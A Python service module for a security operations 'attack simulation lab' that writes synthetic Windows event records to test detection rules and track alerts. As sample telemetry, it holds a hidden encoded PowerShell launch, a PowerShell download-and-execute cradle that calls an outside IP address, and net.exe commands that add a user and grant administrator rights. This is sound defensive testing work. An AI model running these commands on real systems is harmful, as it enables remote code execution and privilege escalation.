"""Attack Simulation Lab Service: Controlled execution, rate limiting, cancellation, and workflow tracking."""

from collections import defaultdict, deque
from datetime import datetime, timedelta, timezone
import json
from threading import Lock
import time
from typing import Any, Deque, Dict, List
import uuid
from fastapi import HTTPException, status
from sqlalchemy.orm import Session

from app.models import Alert, SecurityEvent, SimulationEvent, SimulationRun
from app.schemas import SimulationRunRequest
from app.services.detection_engine import (
    compute_event_hash,
    run_detection_engine,
    sync_endpoint_from_event,
)
from app.services.realtime_service import publish_soc_event
from app.services.simulation_scenarios import SCENARIOS_BY_KEY, SIMULATION_SCENARIOS


MAX_SIMULATIONS_PER_MINUTE = 8
MAX_EXECUTION_SECONDS = 15
_SIM_RATE_LOG: Dict[str, Deque[datetime]] = defaultdict(deque)
_SIM_LOCK = Lock()


def clear_simulation_rate_limits() -> None:
    with _SIM_LOCK:
        _SIM_RATE_LOG.clear()


def _enforce_simulation_rate_limit(username: str) -> None:
    now = datetime.now(timezone.utc)
    cutoff = now - timedelta(seconds=60)
    with _SIM_LOCK:
        q = _SIM_RATE_LOG[username]
        while q and q[0] < cutoff:
            q.popleft()
        if len(q) >= MAX_SIMULATIONS_PER_MINUTE:
            raise HTTPException(
                status_code=status.HTTP_429_TOO_MANY_REQUESTS,
                detail="Simulation rate limit exceeded (max 8 lab simulations per minute).",
            )
        q.append(now)


def _serialize_simulation(run: SimulationRun, include_events: bool = False) -> Dict[str, Any]:
    out = {
        "id": run.id,
        "simulation_uid": run.simulation_uid,
        "scenario_key": run.scenario_key,
        "scenario_name": run.scenario_name,
        "scenario_description": run.scenario_description,
        "severity": run.severity,
        "status": run.status,
        "hostname": run.hostname,
        "username": run.username,
        "source_ip": run.source_ip,
        "initiated_by": run.initiated_by,
        "data_source": run.data_source,
        "events_generated_count": run.events_generated_count,
        "alerts_triggered_count": run.alerts_triggered_count,
        "evaluated_rule_key": run.evaluated_rule_key,
        "detection_result": run.detection_result,
        "generated_alert_uids": json.loads(run.generated_alert_uids or "[]"),
        "mitre_technique": run.mitre_technique,
        "recommendations": json.loads(run.recommendations or "[]"),
        "workflow_steps": json.loads(run.workflow_steps or "[]"),
        "duration_ms": run.duration_ms,
        "started_at": run.started_at.isoformat(),
        "completed_at": run.completed_at.isoformat() if run.completed_at else None,
    }
    if include_events:
        out["events"] = [
            {
                "event_uid": ev.event_uid,
                "event_id": ev.event_id,
                "source_type": ev.source_type,
                "hostname": ev.hostname,
                "username": ev.username,
                "source_ip": ev.source_ip,
                "severity": ev.severity,
                "description": ev.description,
                "data_source": ev.data_source,
                "timestamp": ev.timestamp.isoformat(),
            }
            for ev in run.events
        ]
    return out


def list_scenarios() -> List[Dict[str, Any]]:
    return SIMULATION_SCENARIOS


def execute_controlled_simulation(
    db: Session,
    payload: SimulationRunRequest,
    actor: str,
) -> Dict[str, Any]:
    _enforce_simulation_rate_limit(actor)
    meta = SCENARIOS_BY_KEY.get(payload.scenario_key)
    if not meta:
        raise HTTPException(status_code=400, detail="Unknown simulation scenario")

    t0 = time.perf_counter()
    now = datetime.now(timezone.utc)
    sim_uid = f"SIM-{uuid.uuid4().hex[:8].upper()}"

    run = SimulationRun(
        simulation_uid=sim_uid,
        scenario_key=meta["scenario_key"],
        scenario_name=meta["name"],
        scenario_description=meta["description"],
        severity=meta["severity"],
        status="running",
        hostname=payload.hostname,
        username=payload.username,
        source_ip=payload.source_ip,
        initiated_by=actor,
        data_source="simulated",
        evaluated_rule_key=meta["expected_rule_key"],
        mitre_technique=meta["mitre_technique"],
        recommendations=json.dumps(meta["recommendations"]),
        started_at=now,
    )
    db.add(run)
    db.flush()

    synthetic_specs: List[Dict[str, Any]] = []
    if payload.scenario_key == "brute_force_login":
        for i in range(6):
            synthetic_specs.append({
                "offset_sec": 50 - i * 7,
                "event_id": 4625,
                "source_type": "WindowsSecurity",
                "channel": "Security",
                "status": "failure",
                "severity": "high",
                "logon_type": 3,
                "description": f"[SIMULATED LAB] Failed logon attempt #{i + 1} (0xC000006A) from {payload.source_ip}",
            })
    elif payload.scenario_key == "suspicious_powershell":
        synthetic_specs.append({
            "offset_sec": 12,
            "event_id": 4688,
            "source_type": "WindowsSecurity",
            "channel": "Security",
            "status": "warning",
            "severity": "critical",
            "process_name": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "parent_process": "C:\\Windows\\System32\\cmd.exe",
            "command_line": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
            "description": "[SIMULATED LAB] Process Creation (4688): Hidden encoded PowerShell launched via cmd.exe",
        })
        synthetic_specs.append({
            "offset_sec": 6,
            "event_id": 4104,
            "source_type": "PowerShell",
            "channel": "Microsoft-Windows-PowerShell/Operational",
            "status": "warning",
            "severity": "critical",
            "process_name": "powershell.exe",
            "command_line": "IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.47/lab-test.ps1')",
            "description": "[SIMULATED LAB] PowerShell ScriptBlock (4104) captured IEX DownloadString cradle",
        })
    elif payload.scenario_key == "unauthorized_account_creation":
        synthetic_specs.append({
            "offset_sec": 8,
            "event_id": 4720,
            "source_type": "WindowsSecurity",
            "channel": "Security",
            "status": "warning",
            "severity": "high",
            "process_name": "net.exe",
            "command_line": f"net user svc_lab_{payload.username} /add",
            "description": f"[SIMULATED LAB] User account 'svc_lab_{payload.username}' created without approved change ticket",
        })
    elif payload.scenario_key == "suspicious_remote_login":
        synthetic_specs.append({
            "offset_sec": 8,
            "event_id": 4624,
            "source_type": "WindowsSecurity",
            "channel": "Security",
            "status": "success",
            "severity": "high",
            "logon_type": 10,
            "description": f"[SIMULATED LAB] External RDP logon (LogonType 10) succeeded for {payload.username} from {payload.source_ip}",
        })
    elif payload.scenario_key == "privilege_activity":
        # Benign routine SYSTEM 4672 to demonstrate contextual filtering
        synthetic_specs.append({
            "offset_sec": 18,
            "event_id": 4672,
            "source_type": "WindowsSecurity",
            "channel": "Security",
            "status": "info",
            "severity": "low",
            "username_override": "SYSTEM",
            "description": "[SIMULATED LAB] Routine SYSTEM logon Special Privileges Assigned (4672) - benign baseline",
        })
        # Suspicious privileged local group addition (4732)
        synthetic_specs.append({
            "offset_sec": 8,
            "event_id": 4732,
            "source_type": "WindowsSecurity",
            "channel": "Security",
            "status": "warning",
            "severity": "critical",
            "process_name": "net.exe",
            "command_line": f"net localgroup Administrators {payload.username} /add",
            "description": f"[SIMULATED LAB] Member '{payload.username}' added to privileged local group 'Administrators'",
        })

    created_sec_events: List[SecurityEvent] = []
    for idx, spec in enumerate(synthetic_specs):
        if (time.perf_counter() - t0) > MAX_EXECUTION_SECONDS:
            run.status = "cancelled"
            run.detection_result = "Cancelled due to simulation execution time limit"
            run.completed_at = datetime.now(timezone.utc)
            db.commit()
            return _serialize_simulation(run, include_events=True)

        ts = now - timedelta(seconds=spec["offset_sec"])
        ev_uid = f"EVT-LAB-{uuid.uuid4().hex[:8].upper()}"
        ev_user = spec.get("username_override", payload.username)
        ev_hash = compute_event_hash(
            ts,
            spec["event_id"],
            payload.hostname,
            ev_user,
            payload.source_ip,
            spec.get("command_line"),
            spec["description"],
        )
        if db.query(SecurityEvent).filter(SecurityEvent.event_hash == ev_hash).first():
            ts = ts - timedelta(milliseconds=idx + 1)
            ev_hash = f"{ev_hash[:56]}{uuid.uuid4().hex[:8]}"

        sec_ev = SecurityEvent(
            event_uid=ev_uid,
            timestamp=ts,
            event_id=spec["event_id"],
            source_type=spec["source_type"],
            channel=spec["channel"],
            hostname=payload.hostname,
            username=ev_user,
            source_ip=payload.source_ip,
            process_name=spec.get("process_name"),
            command_line=spec.get("command_line"),
            parent_process=spec.get("parent_process"),
            logon_type=spec.get("logon_type"),
            status=spec["status"],
            severity=spec["severity"],
            description=spec["description"],
            raw_log=json.dumps({
                "EventID": spec["event_id"],
                "Computer": payload.hostname,
                "TargetUserName": ev_user,
                "IpAddress": payload.source_ip,
                "SimulationUID": sim_uid,
                "Simulated": True,
            }),
            data_source="simulated",
            event_hash=ev_hash,
        )
        db.add(sec_ev)
        sync_endpoint_from_event(db, sec_ev)
        created_sec_events.append(sec_ev)

        db.add(
            SimulationEvent(
                simulation_id=run.id,
                event_uid=ev_uid,
                event_id=spec["event_id"],
                source_type=spec["source_type"],
                hostname=payload.hostname,
                username=ev_user,
                source_ip=payload.source_ip,
                severity=spec["severity"],
                description=spec["description"],
                data_source="simulated",
                timestamp=ts,
            )
        )

    db.commit()

    # Evaluate detection engine
    triggered_alerts = run_detection_engine(db, lookback_hours=24)
    matching_rule_alerts = [a for a in triggered_alerts if a.rule_key == meta["expected_rule_key"]]
    # If an active alert already existed and absorbed evidence, look up active alert for that rule+host
    if not matching_rule_alerts:
        active_existing = (
            db.query(Alert)
            .filter(
                Alert.rule_key == meta["expected_rule_key"],
                Alert.hostname == payload.hostname,
                Alert.status.in_(["new", "acknowledged", "investigating"]),
            )
            .order_by(Alert.detected_at.desc())
            .first()
        )
        alert_uids = [active_existing.alert_uid] if active_existing else [a.alert_uid for a in triggered_alerts]
        detection_summary = (
            f"Rule '{meta['expected_rule_key']}' correlated simulated events into active alert {active_existing.alert_uid}."
            if active_existing
            else "Detection rule evaluated simulated telemetry; check rule enabled state or threshold."
        )
    else:
        alert_uids = [a.alert_uid for a in matching_rule_alerts]
        detection_summary = (
            f"Rule '{meta['expected_rule_key']}' fired and generated {len(matching_rule_alerts)} new alert(s): {', '.join(alert_uids)}."
        )

    duration_ms = int((time.perf_counter() - t0) * 1000)
    workflow = [
        {"step": 1, "label": "Simulation Initiated", "detail": f"{sim_uid} started by {actor} (SIMULATED LAB)"},
        {"step": 2, "label": "Scenario Description", "detail": meta["description"]},
        {"step": 3, "label": "Test Events Generated", "detail": f"{len(created_sec_events)} synthetic events written (data_source='simulated')"},
        {"step": 4, "label": "Detection Rule Evaluated", "detail": f"Evaluated rule '{meta['expected_rule_key']}'"},
        {"step": 5, "label": "Detection Result", "detail": detection_summary},
        {"step": 6, "label": "Alert Generated", "detail": ", ".join(alert_uids) if alert_uids else "None"},
        {"step": 7, "label": "MITRE ATT&CK Technique", "detail": f"{meta['mitre_tactic']} — {meta['mitre_technique']}"},
        {"step": 8, "label": "Investigation Recommendations", "detail": "; ".join(meta["recommendations"])},
        {"step": 9, "label": "Simulation Completion Status", "detail": f"Completed in {duration_ms}ms"},
    ]

    run.status = "completed"
    run.events_generated_count = len(created_sec_events)
    run.alerts_triggered_count = len(alert_uids)
    run.detection_result = detection_summary
    run.generated_alert_uids = json.dumps(alert_uids)
    run.workflow_steps = json.dumps(workflow)
    run.duration_ms = duration_ms
    run.completed_at = datetime.now(timezone.utc)
    db.commit()
    db.refresh(run)

    # Publish real-time WebSocket notifications
    for ev in created_sec_events[-2:]:
        publish_soc_event(
            "security_event.created",
            {
                "event_uid": ev.event_uid,
                "event_id": ev.event_id,
                "hostname": ev.hostname,
                "username": ev.username,
                "severity": ev.severity,
                "data_source": "simulated",
                "description": ev.description,
            },
            notification_id=f"ev:{ev.event_uid}",
        )
    for al in triggered_alerts:
        publish_soc_event(
            "alert.created",
            {
                "id": al.id,
                "alert_uid": al.alert_uid,
                "title": al.title,
                "severity": al.severity,
                "hostname": al.hostname,
                "confidence_score": al.confidence_score,
                "data_source": al.data_source,
            },
            notification_id=f"alert:{al.alert_uid}",
        )
    publish_soc_event(
        "endpoint.status_changed",
        {"hostname": payload.hostname, "data_source": "simulated", "event": "telemetry_updated"},
    )

    return _serialize_simulation(run, include_events=True)


def list_simulation_history(db: Session, limit: int = 30) -> List[Dict[str, Any]]:
    runs = (
        db.query(SimulationRun)
        .order_by(SimulationRun.started_at.desc())
        .limit(min(limit, 100))
        .all()
    )
    return [_serialize_simulation(r, include_events=False) for r in runs]


def get_simulation_detail(db: Session, sim_id: int) -> Dict[str, Any]:
    run = db.query(SimulationRun).filter(SimulationRun.id == sim_id).first()
    if not run:
        raise HTTPException(status_code=404, detail="Simulation run not found")
    return _serialize_simulation(run, include_events=True)


def cancel_simulation_run(db: Session, sim_id: int, actor: str) -> Dict[str, Any]:
    run = db.query(SimulationRun).filter(SimulationRun.id == sim_id).first()
    if not run:
        raise HTTPException(status_code=404, detail="Simulation run not found")
    if run.status in ("completed", "cancelled"):
        return _serialize_simulation(run, include_events=True)
    run.status = "cancelled"
    run.detection_result = f"Simulation cancelled by {actor}"
    run.completed_at = datetime.now(timezone.utc)
    db.commit()
    db.refresh(run)
    return _serialize_simulation(run, include_events=True)
